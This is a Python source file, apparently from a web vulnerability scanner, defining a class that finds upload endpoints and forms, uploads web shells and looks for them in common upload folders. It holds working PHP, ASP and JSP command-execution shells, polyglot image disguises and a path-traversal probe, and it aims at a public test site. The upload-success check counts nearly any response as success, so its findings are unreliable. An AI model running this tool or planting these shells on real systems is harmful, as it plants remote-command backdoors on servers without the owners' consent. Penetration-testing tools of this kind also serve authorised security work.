# src/file_upload.py
import requests
import os
from urllib.parse import urljoin

class FileUploadTester:
    def __init__(self, base_url, session):
        self.base_url = base_url
        self.session = session
        
        # Malicious file contents
        self.malicious_files = {
            'shell.php': '<?php system($_GET["cmd"]); ?>',
            'shell.php5': '<?php system($_GET["cmd"]); ?>',
            'shell.phtml': '<?php system($_GET["cmd"]); ?>',
            'test.jpg.php': 'GIF89a<?php system($_GET["cmd"]); ?>',
            'shell.asp': '<%@ Page Language="C#" %>\n<% System.Diagnostics.Process.Start(Request["cmd"]); %>',
            'shell.aspx': '<%@ Page Language="C#" %>\n<% System.Diagnostics.Process.Start(Request["cmd"]); %>',
            'shell.jsp': '<%@ page import="java.util.*" %>\n<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>',
            'shell.jspx': '<%@ page import="java.util.*" %>\n<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>',
            'test.png': '‰PNG\r\n\x1a\n<?php system($_GET["cmd"]); ?>',  # Fake PNG with PHP
        }
        
        self.upload_endpoints = [
            '/upload', '/admin/upload', '/image/upload', '/file/upload',
            '/upload.php', '/upload.aspx', '/upload.jsp',
            '/admin/upload.php', '/users/upload', '/profile/upload'
        ]
    
    def test_all(self):
        """Test all upload functionalities"""
        vulnerabilities = []
        
        print("[Upload] Testing file upload vulnerabilities...")
        
        # Test common upload endpoints
        for endpoint in self.upload_endpoints:
            upload_url = urljoin(self.base_url, endpoint)
            try:
                response = self.session.get(upload_url, timeout=5)
                if response.status_code == 200:
                    print(f"  Testing upload endpoint: {endpoint}")
                    endpoint_vulns = self.test_upload_endpoint(upload_url)
                    vulnerabilities.extend(endpoint_vulns)
            except:
                continue
        
        # Test for unrestricted upload in any forms found
        vulnerabilities.extend(self.test_forms_for_upload())
        
        print(f"[Upload] Found {len(vulnerabilities)} file upload vulnerabilities")
        return vulnerabilities
    
    def test_upload_endpoint(self, upload_url):
        """Test a specific upload endpoint"""
        vulnerabilities = []
        
        for filename, content in self.malicious_files.items():
            try:
                files = {'file': (filename, content, 'application/octet-stream')}
                data = {'submit': 'upload'}  # Common submit button name
                
                response = self.session.post(upload_url, files=files, data=data, timeout=10)
                
                # Check if upload was successful
                if self.is_upload_successful(response, filename):
                    # Try to access the uploaded file
                    access_result = self.test_file_access(filename)
                    if access_result:
                        vulnerabilities.append({
                            'type': 'Unrestricted File Upload',
                            'severity': 'Critical',
                            'description': f'Malicious file uploaded and accessible: {filename}',
                            'evidence': f'Upload URL: {upload_url} | File: {filename} | Accessible at: {access_result}',
                            'upload_url': upload_url,
                            'shell_url': access_result
                        })
                        print(f"[!] File upload vulnerability: {filename}")
                        break
                        
            except Exception as e:
                continue
        
        return vulnerabilities
    
    def test_forms_for_upload(self):
        """Scan for upload forms on all pages"""
        vulnerabilities = []
        
        # Common pages that might have upload forms
        test_pages = ['/', '/profile', '/admin', '/user/profile']
        
        for page in test_pages:
            page_url = urljoin(self.base_url, page)
            try:
                response = self.session.get(page_url)
                if '<input type="file"' in response.text:
                    print(f"  Found file upload form on: {page}")
                    # Try to upload through this form
                    form_vulns = self.test_upload_form(page_url, response.text)
                    vulnerabilities.extend(form_vulns)
            except:
                continue
        
        return vulnerabilities
    
    def test_upload_form(self, page_url, html_content):
        """Test upload functionality in a form"""
        vulnerabilities = []
        
        # Extract form details
        import re
        forms = re.findall(r'<form[^>]*>.*?</form>', html_content, re.DOTALL)
        
        for form in forms:
            if 'type="file"' in form:
                # Extract form action and method
                action_match = re.search(r'action=[\'"]([^\'"]*)[\'"]', form)
                method_match = re.search(r'method=[\'"]([^\'"]*)[\'"]', form, re.IGNORECASE)
                
                action = action_match.group(1) if action_match else page_url
                method = method_match.group(1).upper() if method_match else 'POST'
                
                action_url = urljoin(self.base_url, action)
                
                # Try to upload malicious file
                for filename, content in self.malicious_files.items():
                    try:
                        files = {'file': (filename, content, 'application/octet-stream')}
                        
                        # Also include other form fields that might be required
                        input_fields = re.findall(r'<input[^>]*name=[\'"]([^\'"]*)[\'"][^>]*>', form)
                        data = {}
                        for field in input_fields:
                            if field != 'file':
                                data[field] = 'test'
                        
                        if method == 'POST':
                            response = self.session.post(action_url, files=files, data=data, timeout=10)
                        else:
                            response = self.session.get(action_url, params={**data, 'file': files}, timeout=10)
                        
                        if self.is_upload_successful(response, filename):
                            access_result = self.test_file_access(filename)
                            if access_result:
                                vulnerabilities.append({
                                    'type': 'Unrestricted File Upload - Form',
                                    'severity': 'Critical',
                                    'description': f'File upload via form: {filename}',
                                    'evidence': f'Form URL: {page_url} | File: {filename} | Accessible at: {access_result}',
                                    'upload_url': action_url,
                                    'shell_url': access_result
                                })
                                print(f"[!] Form upload vulnerability: {filename}")
                                break
                                
                    except Exception as e:
                        continue
        
        return vulnerabilities
    
    def is_upload_successful(self, response, filename):
        """Check if file upload was successful"""
        success_indicators = [
            'upload successful', 'file uploaded', 'success',
            filename.lower(), 'uploaded successfully'
        ]
        
        # Also check for error messages that indicate upload attempted
        error_indicators = [
            'invalid file', 'not allowed', 'forbidden', 'error'
        ]
        
        response_lower = response.text.lower()
        
        # If filename appears in response, might be successful
        if any(indicator in response_lower for indicator in success_indicators):
            return True
        
        # If no error messages and response is different from before, might be success
        if not any(indicator in response_lower for indicator in error_indicators):
            return True
        
        return False
    
    def test_file_access(self, filename):
        """Try to access the uploaded file"""
        # Common upload directories
        common_dirs = [
            '/uploads/', '/upload/', '/files/', '/images/', '/assets/',
            '/uploaded/', '/userfiles/', '/media/', '/tmp/', '/temp/'
        ]
        
        # Try different access patterns
        access_patterns = [
            filename,
            f"uploads/{filename}",
            f"upload/{filename}",
            f"images/{filename}",
            f"files/{filename}",
            f"../{filename}",  # Path traversal attempt
        ]
        
        for pattern in access_patterns:
            for base_dir in common_dirs:
                test_url = urljoin(self.base_url, base_dir + pattern)
                try:
                    response = self.session.get(test_url, timeout=5)
                    if response.status_code == 200:
                        # Verify it's our shell by checking for specific content
                        if 'system' in response.text or 'Runtime' in response.text:
                            print(f"[!] Shell accessible at: {test_url}")
                            return test_url
                except:
                    continue
        
        return None

if __name__ == "__main__":
    import requests
    tester = FileUploadTester("http://testphp.vulnweb.com", requests.Session())
    results = tester.test_all()
    for vuln in results:
        print(f"{vuln['severity']}: {vuln['description']}")